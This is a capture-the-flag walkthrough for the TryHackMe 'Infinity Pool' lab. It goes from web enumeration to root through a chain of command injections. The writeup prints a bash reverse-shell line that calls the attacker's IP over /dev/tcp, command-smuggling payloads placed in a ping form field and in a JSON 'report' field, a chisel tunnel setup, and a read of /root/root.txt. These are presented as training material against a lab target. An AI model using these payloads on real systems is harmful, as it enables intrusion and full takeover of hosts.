# TryHackMe — Infinity Pool: Writeup

**Room:** [hh-infinitypool](https://tryhackme.com/room/hh-infinitypool-5b3548af)  
**Difficulty:** Medium

---

## 0. Setup

- Attacker machine (Kali): `<KALI_IP>`
- Target: `<TARGET_IP>`

---

## 1. Recon

```bash
nmap -sV -p- --min-rate 1000 <TARGET_IP>
```

HTTP is found on port 80. Opening the site reveals an "Infinity Pool" panel with a host status check form (ping).

---

## 2. Directory Discovery (gobuster + common.txt)

Brute-force web content with the standard wordlist:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -t 40 -x php,html,txt
```

Among the results we find `/status` (and the related `/internal/netcheck`, visible when inspecting the page). Open it:

```bash
curl http://<TARGET_IP>/status
```

The `/status` page contains a form that sends a POST request to `/internal/netcheck` with a `host` field.

---

## 3. OS Command Injection → Reverse Shell (user `web`)

Try the simplest injection:

```bash
curl -s -X POST http://<TARGET_IP>/internal/netcheck \
  --data 'host=127.0.0.1; id'
```

The response contains the output of `id`:

```
uid=1001(web) gid=1001(web) groups=1001(web)
```

Injection confirmed. Get a reverse shell:

```bash
# on Kali
nc -lvnp 4444

# request
curl -s -X POST http://<TARGET_IP>/internal/netcheck \
  --data-urlencode "host=127.0.0.1; bash -c 'bash -i >& /dev/tcp/<KALI_IP>/4444 0>&1'"
```

We get a shell as `web@tryhackme-2404`. Upgrade to a TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## 4. User Flag

```bash
cat ~/user.txt
```

Flag captured (value not disclosed).

---

## 5. Internal Recon — Hidden Loopback Services

List processes:

```bash
ps aux | grep -E 'python|gunicorn|flask|wsgi'
```

We see three services:

| Service | User | Bind | Path |
|---|---|---|---|
| edge | `web` | `0.0.0.0:80` | `/var/www/infinity_pool/edge` |
| automation | **`root`** | `127.0.0.1:9000` | `/var/www/infinity_pool/automation` |
| watchtower | `svc-watch` | `127.0.0.1:3000` | `/var/www/infinity_pool/watchtower` |

Automation runs as root and listens only on loopback — an obvious target. Check the edge source to confirm the injection:

```bash
cat /var/www/infinity_pool/edge/app.py
```

```python
subprocess.run(f"ping -c 1 {host}", shell=True, ...)
```

A direct injection, with output returned in the HTML.

---

## 6. Watchtower (:3000) → UCP Credentials

Query watchtower:

```bash
curl -s http://127.0.0.1:3000/
```

We see an "ops console" with endpoints `/api/health` and `/api/config`. Fetch the config:

```bash
curl -s http://127.0.0.1:3000/api/config
```

```json
{"automation_endpoint":"http://127.0.0.1:9000",
 "telephony_portal":"http://127.0.0.1:8080/ucp",
 "telephony_user":"FreePBXUCPTemplateCreator",
 "telephony_pass":"St4yN0t1c3d_2026",
 "ops_note":"UCP still on default template creds ... ROTATE"}
```

We now have FreePBX UCP credentials and the portal address.

---

## 7. Tunneling to Internal Ports (chisel)

Internal ports are reachable from the target but not from Kali. Forward them with chisel.

**On Kali:**

```bash
wget https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_linux_amd64.gz
gunzip chisel_1.10.1_linux_amd64.gz && mv chisel_1.10.1_linux_amd64 chisel && chmod +x chisel
./chisel server -p 8000 --reverse
```

**On the target** (transfer chisel first, e.g. via `python3 -m http.server` on Kali + `wget`):

```bash
chmod +x /tmp/chisel
/tmp/chisel client <KALI_IP>:8000 R:8081:127.0.0.1:8080 R:3001:127.0.0.1:3000 R:9001:127.0.0.1:9000
```

> Local ports `8081/3001/9001` are chosen to avoid conflicts with ports already in use on Kali. Inside the tunnel, the target ports are `8080/3000/9000`.

Verify on Kali:

```bash
curl -s http://127.0.0.1:8081/ucp/ | head -5
curl -s http://127.0.0.1:3001/api/health
```

---

## 8. FreePBX UCP → Automation Key

Open in the Kali browser:

```
http://127.0.0.1:8081/ucp/
```

Login: `FreePBXUCPTemplateCreator` / `St4yN0t1c3d_2026`.

On first login the panel is empty ("you have not dashboard"). Create a Dashboard (the **+** button), then add the **Voicemail** widget.

In the voicemail we find a message containing the Automation Key (a value of the form `cc_auto_...`).

*(Browser-free alternative: `find /var/spool/asterisk -name "msg0000.txt"` and read the `callerid` field.)*

---

## 9. Automation (:9000) → Root via Injection in `report`

Test the `/jobs/export` endpoint with the Bearer key:

```bash
curl -s -X POST http://127.0.0.1:9001/jobs/export \
  -H 'Authorization: Bearer <AUTOMATION_KEY>' \
  -H 'Content-Type: application/json' \
  -d '{"report":"id"}'
```

The response shows that `report` is substituted **as a filename** in the template:

```json
{"command":"tar czf /var/automation/exports/id.tgz /var/automation/data 2>&1", ...}
```

Break out of the template with `;` and a comment `#`:

```bash
curl -s -X POST http://127.0.0.1:9001/jobs/export \
  -H 'Authorization: Bearer <AUTOMATION_KEY>' \
  -H 'Content-Type: application/json' \
  -d '{"report":"x; id; #"}'
```

```json
{"command":"tar czf /var/automation/exports/x; id; #.tgz /var/automation/data 2>&1",
 "output":"uid=0(root) gid=0(root) groups=0(root)\ntar: Cowardly refusing to create an empty archive\n..."}
```

**Root obtained.**

---

## 10. Root Flag

Read the root flag file the same way:

```bash
curl -s -X POST http://127.0.0.1:9001/jobs/export \
  -H 'Authorization: Bearer <AUTOMATION_KEY>' \
  -H 'Content-Type: application/json' \
  -d '{"report":"x; cat /root/root.txt; #"}'
```

The `output` contains the root flag value (not disclosed). Room complete.

---

## Attack Chain (summary)

```
gobuster (common.txt) → /status
edge :80 (web) — command injection in ping
   → reverse shell (web)
   → user.txt
   → ps aux → automation :9000 (root), watchtower :3000 (svc-watch)
   → watchtower /api/config → FreePBX UCP credentials
   → chisel tunnel 8081/3001/9001
   → UCP :8080 → voicemail → Automation Key
   → automation :9000 /jobs/export + Bearer
   → injection in report ("x; id; #") → root
   → /root/root.txt
```

## Key Takeaways

- `common.txt` in gobuster quickly reveals `/status` — don't skip basic enumeration.
- Loopback services (`127.0.0.1`) are invisible to nmap — find them via `ps aux`, `ss -tlnp`.
- `/api/config` often contains credentials and "don't forget to rotate" notes.
- Chisel `R:local:127.0.0.1:remote` is the standard way to reach internal ports.
- Injection may be in an **argument** rather than the command itself (a filename in `tar`); break out with `; ... #`.
- `tar: Cowardly refusing…` is a side effect, not a sign of failure.
